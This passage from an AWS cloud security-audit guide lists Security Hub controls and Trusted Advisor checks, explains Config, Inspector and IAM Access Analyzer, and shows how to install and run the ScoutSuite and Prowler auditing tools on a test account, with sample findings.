     | Network Firewall | NetworkFirewall.6 | Stateless Network Firewall rule groups should not be empty |
     | Network Firewall | NetworkFirewall.9 | Network Firewall firewalls should have deletion protection enabled |
     | Network Firewall | NetworkFirewall.10 | Network Firewall firewalls should have subnet change protection enabled |
     | OpenSearch | OpenSearch.1 | OpenSearch domains should have encryption at rest enabled |
     | OpenSearch | OpenSearch.2 | OpenSearch domains should not be publicly accessible |
     | OpenSearch | OpenSearch.3 | OpenSearch domains should encrypt data sent between nodes |
     | OpenSearch | OpenSearch.4 | OpenSearch domain error logging to CloudWatch Logs should be enabled |
     | OpenSearch | OpenSearch.5 | OpenSearch domains should have audit logging enabled |
     | OpenSearch | OpenSearch.6 | OpenSearch domains should have at least three data nodes |
     | OpenSearch | OpenSearch.7 | OpenSearch domains should have fine-grained access control enabled |
     | OpenSearch | OpenSearch.8 | Connections to OpenSearch domains should use the latest TLS security policy |
     | OpenSearch | OpenSearch.10 | OpenSearch domains should have the latest software update installed |
     | Private CA | PCA.1 | AWS Private CA root certificate authority should be disabled |
     | Route 53 | Route53.2 | Route 53 public hosted zones should log DNS queries |
     | RDS | RDS.1 | RDS snapshots should be private |
     | RDS | RDS.2 | RDS DB instances should prohibit public access |
     | RDS | RDS.3 | RDS DB instances should have encryption at rest enabled |
     | RDS | RDS.4 | RDS cluster and database snapshots should be encrypted at rest |
     | RDS | RDS.5 | RDS DB instances should be configured with multiple Availability Zones |
     | RDS | RDS.6 | Enhanced monitoring should be configured for RDS DB instances |
     | RDS | RDS.7 | RDS clusters should have deletion protection enabled |
     | RDS | RDS.8 | RDS DB instances should have deletion protection enabled |
     | RDS | RDS.9 | RDS DB instances should publish logs to CloudWatch Logs |
     | RDS | RDS.10 | IAM authentication should be configured for RDS instances |
     | RDS | RDS.11 | RDS instances should have automatic backups enabled |
     | RDS | RDS.12 | IAM authentication should be configured for RDS clusters |
     | RDS | RDS.13 | RDS automatic minor version upgrades should be enabled |
     | RDS | RDS.14 | Aurora DB clusters should have backtracking enabled |
     | RDS | RDS.15 | RDS DB clusters should be configured for multiple Availability Zones |
     | RDS | RDS.16 | Aurora DB clusters should copy tags to DB snapshots |
     | RDS | RDS.17 | RDS DB instances should copy tags to snapshots |
     | RDS | RDS.19 | RDS event subscriptions should cover critical cluster events |
     | RDS | RDS.20 | RDS event subscriptions should cover critical database instance events |
     | RDS | RDS.21 | RDS event subscriptions should cover critical parameter group events |
     | RDS | RDS.22 | RDS event subscriptions should cover critical security group events |
     | RDS | RDS.23 | RDS instances should not use a database engine default port |
     | RDS | RDS.24 | RDS database clusters should use a custom administrator username |
     | RDS | RDS.25 | RDS database instances should use a custom administrator username |
     | RDS | RDS.27 | RDS DB clusters should be encrypted at rest |
     | RDS | RDS.34 | Aurora MySQL DB clusters should publish audit logs to CloudWatch Logs |
     | RDS | RDS.35 | RDS DB clusters should have automatic minor version upgrades enabled |
     | RDS | RDS.36 | RDS for PostgreSQL DB instances should publish logs to CloudWatch Logs |
     | RDS | RDS.37 | Aurora PostgreSQL DB clusters should publish logs to CloudWatch Logs |
     | RDS | RDS.40 | RDS for SQL Server DB instances should publish logs to CloudWatch Logs |
     | RDS | RDS.41 | RDS for SQL Server DB instances should be encrypted in transit |
     | RDS | RDS.42 | RDS for MariaDB DB instances should publish logs to CloudWatch Logs |
     | RDS | RDS.43 | RDS DB proxies should require TLS encryption |
     | RDS | RDS.44 | RDS for MariaDB DB instances should be encrypted in transit |
     | RDS | RDS.45 | Aurora MySQL DB clusters should have audit logging enabled |
     | RDS | RDS.46 | RDS DB instances should not be deployed in public subnets with routes to internet gateways |
     | RDS | RDS.47 | RDS for PostgreSQL DB clusters should copy tags to DB snapshots |
     | RDS | RDS.48 | RDS for MySQL DB clusters should copy tags to DB snapshots |
     | RDS | RDS.50 | RDS DB clusters should have an adequate backup retention period |
     | RDS | RDS.51 | RDS global clusters should run on a supported Aurora MySQL version |
     | Redshift | Redshift.1 | Redshift clusters should prohibit public access |
     | Redshift | Redshift.2 | Connections to Redshift clusters should be encrypted in transit |
     | Redshift | Redshift.3 | Redshift clusters should have automatic snapshots enabled |
     | Redshift | Redshift.4 | Redshift clusters should have audit logging enabled |
     | Redshift | Redshift.6 | Redshift should have automatic upgrades to major versions enabled |
     | Redshift | Redshift.7 | Redshift clusters should use enhanced VPC routing |
     | Redshift | Redshift.8 | Redshift clusters should not use the default administrator username |
     | Redshift | Redshift.10 | Redshift clusters should be encrypted at rest |
     | Redshift | Redshift.15 | Redshift security groups should restrict ingress to authorized origins |
     | Redshift | Redshift.18 | Redshift clusters should have Multi-AZ deployments enabled |
     | Redshift Serverless | RedshiftServerless.1 | Redshift Serverless workgroups should use enhanced VPC routing |
     | Redshift Serverless | RedshiftServerless.2 | Connections to Redshift Serverless workgroups should require SSL |
     | Redshift Serverless | RedshiftServerless.3 | Redshift Serverless workgroups should prohibit public access |
     | Redshift Serverless | RedshiftServerless.5 | Redshift Serverless namespaces should not use the default administrator username |
     | Redshift Serverless | RedshiftServerless.6 | Redshift Serverless namespaces should export logs to CloudWatch Logs |
     | S3 | S3.1 | S3 buckets should have Block Public Access settings enabled |
     | S3 | S3.2 | S3 buckets should block public read access |
     | S3 | S3.3 | S3 buckets should block public write access |
     | S3 | S3.5 | S3 buckets should require requests to use TLS |
     | S3 | S3.6 | S3 bucket policies should restrict access from other AWS accounts |
     | S3 | S3.8 | S3 buckets should block public access |
     | S3 | S3.9 | S3 buckets should have server access logging enabled |
     | S3 | S3.12 | ACLs should not be used to manage user access to S3 buckets |
     | S3 | S3.13 | S3 buckets should have lifecycle configurations |
     | S3 | S3.19 | S3 access points should have Block Public Access settings enabled |
     | S3 | S3.24 | S3 Multi-Region Access Points should have Block Public Access settings enabled |
     | S3 | S3.25 | S3 directory buckets should have lifecycle configurations |
     | SageMaker | SageMaker.1 | SageMaker notebook instances should not have direct internet access |
     | SageMaker | SageMaker.2 | SageMaker notebook instances should be launched in a custom VPC |
     | SageMaker | SageMaker.3 | Users should not have root access to SageMaker notebook instances |
     | SageMaker | SageMaker.4 | SageMaker endpoint production variants should have an initial instance count greater than one |
     | SageMaker | SageMaker.5 | SageMaker models should have network isolation enabled |
     | SageMaker | SageMaker.8 | SageMaker notebook instances should run on supported platforms |
     | SageMaker | SageMaker.9 | SageMaker data quality jobs should have inter-container traffic encryption enabled |
     | SageMaker | SageMaker.10 | SageMaker model explainability jobs should have inter-container traffic encryption enabled |
     | SageMaker | SageMaker.11 | SageMaker data quality jobs should have network isolation enabled |
     | SageMaker | SageMaker.12 | SageMaker model bias jobs should have network isolation enabled |
     | SageMaker | SageMaker.13 | SageMaker model quality jobs should have inter-container traffic encryption enabled |
     | SageMaker | SageMaker.14 | SageMaker monitoring schedules should have network isolation enabled |
     | SageMaker | SageMaker.15 | SageMaker model bias jobs should have inter-container traffic encryption enabled |
     | SageMaker | SageMaker.16 | SageMaker models should use private registries in VPC for primary containers |
     | SageMaker | SageMaker.17 | SageMaker feature group offline stores should be encrypted with AWS KMS keys |
     | SageMaker | SageMaker.19 | SageMaker models should use private registries in VPC for multi-container inference pipelines |
     | SageMaker | SageMaker.20 | SageMaker model explainability jobs should have network isolation enabled |
     | SageMaker | SageMaker.22 | SageMaker monitoring schedules should have inter-container traffic encryption enabled |
     | SageMaker | SageMaker.25 | SageMaker model quality jobs should have network isolation enabled |
     | Secrets Manager | SecretsManager.1 | Secrets Manager secrets should have automatic rotation enabled |
     | Secrets Manager | SecretsManager.2 | Secrets Manager secrets configured with automatic rotation should rotate successfully |
     | Secrets Manager | SecretsManager.3 | Unused Secrets Manager secrets should be removed |
     | Secrets Manager | SecretsManager.4 | Secrets Manager secrets should be rotated within a specified number of days |
     | Service Catalog | ServiceCatalog.1 | Service Catalog portfolios should be shared within an AWS organization only |
     | SES | SES.3 | SES configuration sets should have TLS enabled for sending emails |
     | SNS | SNS.4 | SNS topic access policies should not allow public access |
     | SQS | SQS.1 | SQS queues should be encrypted at rest |
     | SQS | SQS.3 | SQS queue access policies should not allow public access |
     | Systems Manager | SSM.1 | EC2 instances should be managed by AWS Systems Manager |
     | Systems Manager | SSM.2 | EC2 instances should have compliant patch status after patch installation |
     | Systems Manager | SSM.3 | EC2 instances should have compliant association status |
     | Systems Manager | SSM.4 | SSM documents should not be public |
     | Systems Manager | SSM.6 | SSM Automation should have CloudWatch logging enabled |
     | Systems Manager | SSM.7 | SSM documents should have block public sharing enabled |
     | Step Functions | StepFunctions.1 | Step Functions state machines should have logging enabled |
     | Transfer Family | Transfer.2 | Transfer Family servers should not use FTP protocol |
     | Transfer Family | Transfer.3 | Transfer Family connectors should have logging enabled |
     | WAF | WAF.1 | AWS WAF Classic Global Web ACL logging should be enabled |
     | WAF | WAF.2 | AWS WAF Classic Regional rules should have at least one condition |
     | WAF | WAF.3 | AWS WAF Classic Regional rule groups should have at least one rule |
     | WAF | WAF.4 | AWS WAF Classic Regional web ACLs should have at least one rule or rule group |
     | WAF | WAF.6 | AWS WAF Classic global rules should have at least one condition |
     | WAF | WAF.7 | AWS WAF Classic global rule groups should have at least one rule |
     | WAF | WAF.8 | AWS WAF Classic global web ACLs should have at least one rule or rule group |
     | WAF | WAF.10 | AWS WAF web ACLs should have at least one rule or rule group |
     | WAF | WAF.12 | AWS WAF rules should have CloudWatch metrics enabled |
     | WorkSpaces | WorkSpaces.1 | WorkSpaces user volumes should be encrypted at rest |
     | WorkSpaces | WorkSpaces.2 | WorkSpaces root volumes should be encrypted at rest |

  
##### 2.2.2 AWS TRUSTED ADVISOR - SECURITY CHECKS
  
- Complementary tool for security health checks and AWS best-practice recommendations.
- The official AWS documentation currently lists 34 standalone Trusted Advisor Security checks (https://docs.aws.amazon.com/awssupport/latest/user/security-checks.html)

- How to find AWS Trusted Advisor
  - Sign in to the AWS Management Console
  - In the top search bar, type Trusted Advisor.
  - Select Trusted Advisor from the search results.
  - Open the Recommendations section.
  - Select the Security category to view security-related checks and findings.
 
- Important notes:
  - Some checks are based on other AWS services. For example, the CloudWatch Log Group Retention Period check uses an AWS Config managed rule.
  - When Security Hub CSPM is enabled, Trusted Advisor can additionally display supported AWS Foundational Security Best Practices findings. These are separate from the 34 standalone checks.
  - Availability depends on your AWS Support plan. Basic Support provides only selected checks; broader access requires an eligible paid plan.
    - Basic Support = 6 selected security checks
    - Developer Support = 6 selected security checks
    - Business Support+ = Full set of Trusted Advisor checks
    - Enterprise Support = Full set of Trusted Advisor checks
    - Unified Operations = Full set of Trusted Advisor checks     

- **Trusted Advisor Security checks**
     | Security domain | Trusted Advisor security check | What it checks / security objective |
     |---|---|---|
     | Network security | Application Load Balancer security group | Checks whether ALB security groups expose unnecessary ports or allow direct internet access to targets. |
     | Logging & monitoring | Amazon CloudWatch Log Group Retention Period | Checks whether CloudWatch log groups have a configured retention period meeting the required minimum. |
     | Vulnerability & patch management | Amazon EC2 instances with Microsoft SQL Server end of support | Identifies EC2 instances running SQL Server versions that have reached or are approaching end of support. |
     | Vulnerability & patch management | Amazon EC2 instances with Microsoft Windows Server end of support | Identifies EC2 instances running unsupported or soon-to-be-unsupported Windows Server versions. |
     | Vulnerability & patch management | Amazon EC2 instances with Ubuntu LTS end of standard support | Identifies EC2 instances running Ubuntu LTS versions that have reached or are approaching end of standard support. |
     | Data protection & encryption | Amazon EFS clients not using data-in-transit encryption | Identifies EFS clients mounting file systems without recommended TLS encryption. |
     | Data protection & encryption | Amazon EBS Public Snapshots | Identifies EBS snapshots that are publicly accessible. |
     | Data protection & encryption | Amazon RDS Aurora storage encryption is turned off | Identifies Aurora database resources without encryption at rest. |
     | Vulnerability & patch management | Amazon RDS engine minor version upgrade is required | Identifies RDS databases that are not running the latest recommended minor engine version, potentially missing security fixes. |
     | Data protection & encryption | Amazon RDS Public Snapshots | Identifies publicly accessible RDS database snapshots. |
     | Network security | Amazon RDS Security Group Access Risk | Identifies overly permissive database security group rules. |
     | Data protection & encryption | Amazon RDS storage encryption is turned off | Identifies RDS databases without encryption at rest. |
     | Network security | Amazon Route 53 mismatching CNAME records pointing directly to S3 buckets | Identifies potentially misconfigured DNS records pointing to S3 buckets. |
     | Email security | Amazon Route 53 MX Resource Record Sets and Sender Policy Framework | Identifies potential email authentication and SPF configuration issues. |
     | Data protection & encryption | Amazon S3 Bucket Permissions | Identifies S3 buckets with potentially insecure permissions or public access. |
     | Network security | Amazon VPC Peering Connections with DNS Resolution Disabled | Identifies VPC peering connections where DNS resolution is disabled. |
     | Network security | Application Load Balancer Target Groups Encrypted Protocol | Checks whether ALB target groups use encrypted communication protocols. |
     | Data protection & encryption | AWS Backup Vault Without Resource-based Policy to Prevent Deletion of Recovery Points | Identifies backup vaults without resource-based policies protecting recovery points against deletion. |
     | Logging & monitoring | AWS CloudTrail Management Event Logging | Checks whether CloudTrail management events are being logged. |
     | Vulnerability & patch management | AWS Lambda Functions Using Deprecated Runtimes | Identifies Lambda functions using deprecated runtime versions that may no longer receive security updates. |
     | Security governance | AWS Well-Architected high risk issues for security | Identifies high-risk security issues recorded during AWS Well-Architected reviews. |
     | Certificate management | CloudFront Custom SSL Certificates in the IAM Certificate Store | Identifies CloudFront custom SSL certificates stored in IAM rather than AWS Certificate Manager (ACM). |
     | Certificate management | CloudFront SSL Certificate on the Origin Server | Checks SSL certificate configuration on CloudFront origin servers. |
     | Network security | ELB Listener Security | Checks the security configuration of Elastic Load Balancer listeners. |
     | Network security | Classic Load Balancer Security Groups | Checks security group configurations associated with Classic Load Balancers. |
     | Identity & access management | Exposed Access Keys | Identifies AWS access keys that AWS has detected as exposed. |
     | Identity & access management | IAM Access Key Rotation | Identifies IAM access keys that have not been rotated according to recommended intervals. |
     | Identity & access management | IAM Access Analyzer External Access | Identifies external access to supported AWS resources through IAM Access Analyzer findings. |
     | Identity & access management | IAM Password Policy | Checks IAM account password policy settings. |
     | Identity & access management | IAM SAML 2.0 Identity Provider | Checks IAM SAML 2.0 identity provider configurations. |
     | Identity & access management | MFA on root account | Checks whether MFA is enabled for the AWS root user. |
     | Identity & access management | Root User Access Key | Identifies access keys associated with the AWS root user. |
     | Network security | Security Groups – Specific Ports Unrestricted | Identifies security groups exposing specific sensitive ports to unrestricted internet access. |
     | Network security | Security Groups – Unrestricted Access | Identifies security groups allowing unrestricted network access. |


##### 2.2.3 AWS CONFIG – RESOURCE CONFIGURATION & COMPLIANCE

- AWS Config is useful to understand: What is deployed, how is it configured, what changed, when did it change, and does it comply with my own configuration policies?
  
- AWS config can be used for 5 main purposes during an audit:
  - Resource inventory and configuration visibility
    - AWS Config provides an inventory of supported AWS resources and their configurations.
  - Configuration history and audit evidence
    - AWS Config maintains configuration history for recorded resources.
  - Configuration compliance against your own security policies
    - AWS Config supports: AWS managed Config rules, Custom Config rules, Conformance Packs.
  - Continuous configuration monitoring and drift detection
    - AWS Config can detect when resources deviate from their expected configurations.
  - Compliance reporting and evidence collection
    - AWS Config Conformance Packs allow you to group configuration rules into a common compliance framework.


##### 2.2.4 AWS INSPECTOR – VULNERABILITY MGMT

- Amazon Inspector continuously assesses supported workloads for vulnerabilities and exposure risks.
  - It primarily evaluates:
    - EC2 instances and images.
    - Container images stored in Amazon ECR.
    - AWS Lambda functions.
  - Key features:
    - Identifies known software vulnerabilities (CVEs).
    - Detects software package vulnerabilities.
    - Evaluates network reachability for supported resources.
    - Prioritizes findings based on risk.
    - Provides continuous vulnerability assessments.

- Use to AWS Inspector to identify vulnerabilities in your audit scope:
  - Log in to the AWS Management Console.
  - Search for Amazon Inspector.
  - Open Amazon Inspector.
  - Select Findings from the left navigation menu.
  - Review the vulnerability findings. You can filter findings by:
    - Severity: Critical, High, Medium, Low.
    - Resource type: EC2, ECR, Lambda.
    - CVE ID.
    - AWS account.
    - Finding status.

- Note: Amazon Inspector is available with AWS Basic Support and has separate service charges based on the resources scanned and usage.

##### 2.2.5 AWS IAM ACCESS ANALYZER

- During an AWS security audit, IAM Access Analyzer can help to identify and investigate excessive or unintended access permissions.
- It analyzes resource-based policies, IAM policies, and access permissions to identify potential security risks, such as:
  - Unintended public access to AWS resources.
  - Access granted to external AWS accounts.
  - Overly permissive resource policies.
  - Unused IAM permissions and roles.
  - Potential violations of security and compliance requirements.
  
- IAM Access Analyzer's main features:
  - External access analysis => Identifies resources accessible outside your AWS account.
  - Unused access analysis => Identifies unused IAM roles, permissions, and credentials where supported.
  - Policy validation => Detects policy errors and security best-practice violations.
  - Policy generation => Helps generate IAM policies based on observed activity.
  - Internal access analysis => Helps identify access paths within an organization or account.
  
- Follow these steps when conducting an AWS security audit.
  - Enable IAM Access Analyzer
    - Open AWS Console.
    - Search for IAM.
    - Select Access Analyzer.
    - Create an analyzer.
    - Select your AWS account or AWS Organization as the zone of trust.
  - Review security findings
    - Navigate to the Findings section and identify:
    - Publicly accessible resources.
    - External AWS account access.
    - Unused IAM roles and permissions.
    - Unintended resource sharing.
  - Investigate identified risks
    - For each finding, check:
    - Which resource is exposed?
    - Which user, role, or external account has access?
    - What permissions are granted?
    - Is the access required for business operations?
  
- Note: Although no paid support plan is required, some IAM Access Analyzer features have separate usage charges.
  - External access analysis => Free
  - Internal access analysis => Charged
  - Unused access analysis => Charged
  - Basic policy validation => Free
  - Custom policy checks => Charged
  - Policy generation => Free

────────────────────────────────


#### 2.3. ASSESS THE SECURITY POSTURE OF AN AWS CLOUD ENVIRONMENT USING 3rd PARTY AUDIT TOOLS

- Use audit tools and scripts to evaluate the security posture of an AWS cloud environment and identify potential misconfigurations across key services such as IAM, EC2, S3, Lambda, VPC, CloudTrail, etc.
- Minimum Roles & Privileges for AWS Security Audit Tools (General Guidance)
  ```
  - All major audit tools recommend using a read‑only IAM role that the tool assumes. This role typically includes:
    + 'SecurityAudit' AWS managed policy
    + 'ReadOnlyAccess' AWS managed policy (optional but common)
  - Some tools check services that the 'SecurityAudit' policy doesn’t fully cover and may require extra read‑only permissions such as:
    + iam:Get*, iam:List*
    + ec2:Describe*
    + s3:GetBucketPolicy, s3:GetEncryptionConfiguration
    + cloudtrail:DescribeTrails, cloudtrail:GetEventSelectors
    + config:Describe*
    + kms:ListKeys, kms:DescribeKey
  ```

- AUDIT TOOL N°1 - [SCOUTSUITE](https://github.com/nccgroup/ScoutSuite)  
  - Scout Suite is an open source multi-cloud security-auditing tool, which enables security posture assessment of cloud environments. Using the APIs exposed by cloud providers, Scout Suite gathers configuration data for manual inspection and highlights risk areas. Rather than going through dozens of pages on the web consoles, Scout Suite presents a clear view of the attack surface automatically.
  - Scout Suite was designed by security consultants/auditors. It is meant to provide a point-in-time security-oriented view of the cloud account it was run in. Once the data has been gathered, all usage may be performed offline.  
    
    ```
    ----------------
    Install via Git
    ----------------
    $ git clone https://github.com/nccgroup/ScoutSuite
    $ cd ScoutSuite
    $ virtualenv -p python3 venv
    $ source venv/bin/activate
    $ pip install -r requirements.txt
    ```
    ```
    ----------------
    Install via PIP
    ----------------
    $ virtualenv -p python3 venv
    $ source venv/bin/activate
    $ pip install scoutsuite
    $ scout --help
    ```
    ```
    --------------
    Help (for AWS)
    --------------
    ┌──(venv)─(auditor㉿kali)-[~/Documents/Tools/Cloud-AWS/ScoutSuite]
    └─$ python scout.py aws -help
    usage: scout.py aws [-h] [-f] [-l] [--max-rate MAX_RATE] [--debug] [--quiet] [--logfile [LOG_FILE]] [--update] [--ruleset [RULESET]] [--no-browser] [--max-workers MAX_WORKERS] [--report-dir REPORT_DIR] [--report-name REPORT_NAME] [--timestamp [TIMESTAMP]] [--services SERVICES [SERVICES ...]] [--list-services] [--skip SKIPPED_SERVICES [SKIPPED_SERVICES ...]] [--exceptions [EXCEPTIONS]] [--result-format {json,sqlite}] [--serve [DATABASE_NAME]] [--host HOST_IP] [--port HOST_PORT] [-p PROFILE | --access-keys] [--access-key-id AWS_ACCESS_KEY_ID] [--secret-access-key AWS_SECRET_ACCESS_KEY] [--session-token AWS_SESSION_TOKEN] [-r REGIONS [REGIONS ...]] [-xr EXCLUDED_REGIONS [EXCLUDED_REGIONS ...]] [--ip-ranges IP_RANGES [IP_RANGES ...]] [--ip-ranges-name-key IP_RANGES_NAME_KEY]
    
    options:
      -h, --help            show this help message and exit
    
    Scout Arguments:
      -f, --force           Overwrite existing files
      -l, --local           Use local data previously fetched and re-run the analysis.
      --max-rate MAX_RATE   Maximum number of API requests per second
      --debug               Print the stack trace when exception occurs
      --quiet               Disables CLI output
      --logfile [LOG_FILE]  Additional output to the specified file
      --update              Reload all the existing data and only overwrite data in scope for this run
      --ruleset [RULESET]   Set of rules to be used during the analysis.
      --no-browser          Do not automatically open the report in the browser.
      --max-workers MAX_WORKERS
                            Maximum number of threads (workers) used by Scout Suite (default is 10)
      --report-dir REPORT_DIR
                            Path of the Scout report.
      --report-name REPORT_NAME
                            Name of the Scout report.
      --timestamp [TIMESTAMP]
                            Timestamp added to the name of the report (default is current time in UTC).
      --services SERVICES [SERVICES ...]
                            Name of in-scope services, defaults to all.
      --list-services       List available services.
      --skip SKIPPED_SERVICES [SKIPPED_SERVICES ...]
                            Name of out-of-scope services.
      --exceptions [EXCEPTIONS]
                            Exception file to use during analysis.
      --result-format {json,sqlite}
                            [EXPERIMENTAL FEATURE] The database file format to use. JSON doesn't require a server to view the report, but cannot be viewed if the result file is over 400mb.
      --serve [DATABASE_NAME]
                            [EXPERIMENTAL FEATURE] Serve the specified result database on the server to show the report. This must be used when the results are exported as an sqlite database.
      --host HOST_IP        [EXPERIMENTAL FEATURE] Address on which you want the server to listen. Defaults to localhost.
      --port HOST_PORT      [EXPERIMENTAL FEATURE] Port on which you want the server to listen. Defaults to 8000.
    
    Authentication modes:
      -p, --profile PROFILE
                            Run with a named profile
      --access-keys         Run with access keys
    
    Authentication parameters:
      --access-key-id AWS_ACCESS_KEY_ID
                            AWS Access Key ID
      --secret-access-key AWS_SECRET_ACCESS_KEY
                            AWS Secret Access Key
      --session-token AWS_SESSION_TOKEN
                            AWS Session Token
    
    Additional arguments:
      -r, --regions REGIONS [REGIONS ...]
                            Name of regions to run the tool in, defaults to all
      -xr, --exclude-regions EXCLUDED_REGIONS [EXCLUDED_REGIONS ...]
                            Name of regions to excluded from execution
      --ip-ranges IP_RANGES [IP_RANGES ...]
                            Config file(s) that contain your known IP ranges
      --ip-ranges-name-key IP_RANGES_NAME_KEY
  
    ```
    ```
    ---------------------------------
    PoC in my AWS test environment
    ---------------------------------
    
    ┌──(venv)─(auditor㉿kali)-[~/Documents/Tools/Cloud-AWS/ScoutSuite]
    └─$ python scout.py aws --access-keys --access-key-id AKIAXXXXXXXXXX --secret-access-key YYYYYYYYYYY --no-browser --report-dir . --report-name cloudsuite-scan-test 
    2026-01-03 20:10:30 kali scout[2717] INFO Launching Scout
    2026-01-03 20:10:30 kali scout[2717] INFO Authenticating to cloud provider
    /home/kali/Documents/Tools/Cloud-AWS/ScoutSuite/ScoutSuite/providers/utils.py:137: SyntaxWarning: invalid escape sequence '\-'
    <SNIP>
    2026-01-03 20:10:33 kali scout[2717] INFO Gathering data from APIs
    2026-01-03 20:10:33 kali scout[2717] INFO Fetching resources for the ACM service
    2026-01-03 20:10:33 kali scout[2717] INFO Fetching resources for the Lambda service
    2026-01-03 20:10:34 kali scout[2717] INFO Fetching resources for the CloudFormation service
    2026-01-03 20:10:34 kali scout[2717] INFO Fetching resources for the CloudTrail service
    2026-01-03 20:10:34 kali scout[2717] INFO Fetching resources for the CloudWatch service
    2026-01-03 20:10:35 kali scout[2717] INFO Fetching resources for the CloudFront service
    2026-01-03 20:10:35 kali scout[2717] INFO Fetching resources for the CodeBuild service
    2026-01-03 20:10:36 kali scout[2717] INFO Fetching resources for the Config service
    2026-01-03 20:10:36 kali scout[2717] INFO Fetching resources for the Direct Connect service
    2026-01-03 20:10:37 kali scout[2717] INFO Fetching resources for the DynamoDB service
    2026-01-03 20:10:37 kali scout[2717] INFO Fetching resources for the EC2 service
    2026-01-03 20:10:38 kali scout[2717] INFO Fetching resources for the EFS service
    2026-01-03 20:10:38 kali scout[2717] INFO Fetching resources for the ElastiCache service
    2026-01-03 20:10:38 kali scout[2717] INFO Fetching resources for the ELB service
    2026-01-03 20:10:39 kali scout[2717] INFO Fetching resources for the ELBv2 service
    2026-01-03 20:10:39 kali scout[2717] INFO Fetching resources for the EMR service
    2026-01-03 20:10:40 kali scout[2717] INFO Fetching resources for the IAM service
    2026-01-03 20:10:40 kali scout[2717] INFO Fetching resources for the KMS service
    2026-01-03 20:10:40 kali scout[2717] INFO Fetching resources for the RDS service
    2026-01-03 20:10:41 kali scout[2717] INFO Fetching resources for the RedShift service
    2026-01-03 20:10:41 kali scout[2717] INFO Fetching resources for the Route53 service
    2026-01-03 20:10:41 kali scout[2717] INFO Fetching resources for the S3 service
    2026-01-03 20:10:42 kali scout[2717] INFO Fetching resources for the SES service
    2026-01-03 20:10:43 kali scout[2717] INFO Fetching resources for the SNS service
    2026-01-03 20:10:43 kali scout[2717] INFO Fetching resources for the SQS service
    2026-01-03 20:10:43 kali scout[2717] INFO Fetching resources for the VPC service
    2026-01-03 20:10:44 kali scout[2717] INFO Fetching resources for the Secrets Manager service
    2026-01-03 20:11:48 kali scout[2717] INFO Running pre-processing engine
    2026-01-03 20:11:48 kali scout[2717] INFO Running rule engine
    2026-01-03 20:11:51 kali scout[2717] INFO Applying display filters
    2026-01-03 20:11:51 kali scout[2717] INFO Running post-processing engine
    2026-01-03 20:11:51 kali scout[2717] INFO Saving data to ./scoutsuite-results/scoutsuite_results_cloudsuite-scan-test.js
    2026-01-03 20:11:52 kali scout[2717] INFO Saving data to ./scoutsuite-results/scoutsuite_exceptions_cloudsuite-scan-test.js
    2026-01-03 20:11:52 kali scout[2717] INFO Creating ./cloudsuite-scan-test.html
    ```
    ```
    ---------------------------------------------------------------------------------------------------
    Examples of security issues identified in my vulnerable AWS test environment for IAM, EC2, and VPC
    ---------------------------------------------------------------------------------------------------
    
    ----- IAM service -----
    
    Danger (Red) 
    + AssumeRole Policy Allows All Principals
    + Credentials Unused for 90 Days or Greater Are Not Disabled
    + Cross-Account AssumeRole Policy Lacks External ID and MFA
    + Lack of Key Rotation for 90 Days (Key Status: Active)
    + Managed Policy Allows All Actions
    + Minimum Password Length Too Short
    + Password Expiration Disabled
    + Password Policy Allows the Reuse of Passwords
    + Passwords Expire after 90 Days
    + Root Account Used Recently
    + Root Account without Hardware MFA 
    
    Good (Green)
    + Group with Inline Policies
    + Group with No Users
    + Lack of Key Rotation for 90 Days (Key Status: Inactive)
    + Managed Policy Allows "iam:PassRole" For All Resources
    + Managed Policy Allows "NotActions"
    + Managed Policy Allows "sts:AssumeRole" For All Resources
    + Managed Policy Not Attached to Any Entity
    + Policy with Denied User Actions for Group Objects
    + Role with Inline Policies
    + Root Account Has Active Keys
    + Root Account Has Active X.509 Certs
    + Root Account without MFA
    + User with inline Policies
    + User with Multiple API Keys
    + User with Password and Keys Enabled
    + User without MFA 
    
    ----- EC2 service -----
  
    Danger (Red) 
    + EBS Volume Not Encrypted
    + Security Group Opens SSH Port to All
    
    Warning (Amber)
    + EBS Encryption By Default Is Disabled
    + Non-empty Rulesets for Default Security Groups
    + Security Group Opens All Ports
    + Unrestricted Network Traffic within Security Group
    + Unused Security Group 
    
    Good (Green)
    + Default Security Groups in Use
    + Potential Secret in Instance User Data
    + Security Group Allows ICMP Traffic to All
    + Security Group Opens All Ports to All
    + Security Group Opens DNS Port to All
    + Security Group Opens FTP Port
    + Security Group Opens MongoDB Port to All
    + Security Group Opens MsSQL Port to All
    + Security Group Opens MySQL Port to All
    + Security Group Opens NFS Port to All
    + Security Group Opens Oracle DB Port to All
    + Security Group Opens PostgreSQL Port to All
    + Security Group Opens RDP Port to All
    + Security Group Opens SMTP Port to All
    + Security Group Opens TCP Port to All
    + Security Group Opens Telnet Port
    + Security Group Opens UDP Port to All
    + Security Group Uses Port Range
    + Security Group Whitelists AWS CIDRs
  
    ----- VPC Dashboard -----
    
    Warning (Amber)
    + Network ACLs Allow All egress Traffic (default)
    + Network ACLs Allow All ingress Traffic (default)
    + Subnet with "Allow All" egress NACLs
    + Subnet with "Allow All" ingress NACLs
    + Subnet without a Flow Log
    
    Good (Green)
    + Network ACLs Allow All egress Traffic (custom)
    + Network ACLs Allow All ingress Traffic (custom)
    + Unused Network ACLs
    ```

  
- AUDIT TOOL N°2 - [PROWLER](https://github.com/prowler-cloud/prowler)  
  - Prowler is an Open Cloud Security platform trusted by thousands to automate security and compliance in any cloud environment. With hundreds of ready-to-use checks and compliance frameworks, Prowler delivers real-time, customizable monitoring and seamless integrations, making cloud security simple, scalable, and cost-effective for organizations of any size.
    
    ```
    --------------------------------------------------------------
    Install Prowler CLI - Pip package (with Python >3.9.1, <3.13)
    --------------------------------------------------------------
    $ virtualenv -p python3 venv2
    $ source venv2/bin/activate
    $ pip install prowler
    ```
    ```
    ---------------------------------------------------------------------------------------
    Install Prowler CLI from GitHub (Python >3.9.1, <3.13 is required with pip and Poetry)
    ---------------------------------------------------------------------------------------
    $ git clone https://github.com/prowler-cloud/prowler
    $ cd prowler
    $ eval $(poetry env activate)
    $ poetry install
    ```
    ```
    --------------
    Help (for AWS)
    --------------
  
    $ prowler aws -h
    usage: prowler aws [-h] [-q] [-M {csv,json,json-asff,html,json-ocsf} [{csv,json,json-asff,html,json-ocsf} ...]] [-F [OUTPUT_FILENAME]] [-o [OUTPUT_DIRECTORY]] [--verbose] [-z] [-b] [--slack]
                       [--unix-timestamp] [--log-level {DEBUG,INFO,WARNING,ERROR,CRITICAL}] [--log-file [LOG_FILE]] [--only-logs] [-c CHECKS [CHECKS ...]] [-C [CHECKS_FILE]] [-s SERVICES [SERVICES ...]]
                       [--severity {informational,low,medium,high,critical} [{informational,low,medium,high,critical} ...]]
